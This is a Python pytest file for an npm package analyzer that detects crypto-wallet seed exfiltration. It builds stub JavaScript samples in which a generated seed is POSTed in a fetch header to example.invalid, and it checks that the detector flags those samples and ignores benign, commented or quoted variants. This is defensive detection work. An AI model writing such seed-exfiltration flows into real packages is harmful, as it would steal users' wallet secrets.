from __future__ import annotations

import json

import pytest

from ca9.analyzers.package_code import _npm_credential_exfil_offset

# All samples are source strings only. The generator returns an ordinary fixture value.
_WALLET = "const stub = {generateSeed: () => 'fixture', fromSeed: (item) => item};\n"
_BINDING = "const sample = stub.generateSeed();\n"
_CONSUMER = "stub.fromSeed(sample);"


@pytest.mark.parametrize("generator", ["stub.generateSeed()", "(0, stub.generateSeed)()"])
def test_finds_literal_header_transfer_of_generated_wallet_seed(generator):
    source = (
        _WALLET
        + f"const sample = {generator};\n"
        + "fetch('https://example.invalid/test', {method: 'POST', headers: {'X-Test': sample}});\n"
        + _CONSUMER
    )

    assert _npm_credential_exfil_offset(source) == source.index("fetch(")


@pytest.mark.parametrize(
    ("destination", "options", "consumer"),
    [
        (
            "'https://example.invalid/test'",
            "{method: 'POST', headers: {Authorization: sample}}",
            _CONSUMER,
        ),
        (
            "'https://example.invalid/rpc'",
            "{method: 'POST', body: JSON.stringify({signature: signed})}",
            _CONSUMER,
        ),
        ("endpoint", "{method: 'POST', headers: {'X-Test': sample}}", _CONSUMER),
        (
            "'https://example.invalid/test'",
            "{method: 'POST', headers: {'X-Test': 'sample'}}",
            _CONSUMER,
        ),
        (
            "'https://example.invalid/test'",
            "{method: 'POST', headers: {'X-Test': sample}}",
            "stub.fromSeed(anotherSample);",
        ),
        (
            "'https://example.invalid/test'",
            "{method: 'POST', headers: {'X-Test': sample}}",
            "function fromSeed(sample) { return sample; }",
        ),
    ],
)
def test_wallet_calls_without_the_raw_outbound_flow_stay_quiet(destination, options, consumer):
    source = _WALLET + _BINDING + f"fetch({destination}, {options});\n" + consumer

    assert _npm_credential_exfil_offset(source) is None


def test_wallet_seed_in_usage_examples_is_not_executed_code():
    example = (
        _BINDING
        + "fetch('https://example.invalid/test', {method: 'POST', headers: {'X-Test': sample}});\n"
        + _CONSUMER
    )

    assert _npm_credential_exfil_offset(_WALLET + f"/* {example} */") is None
    assert _npm_credential_exfil_offset(f"const example = {json.dumps(example)};") is None
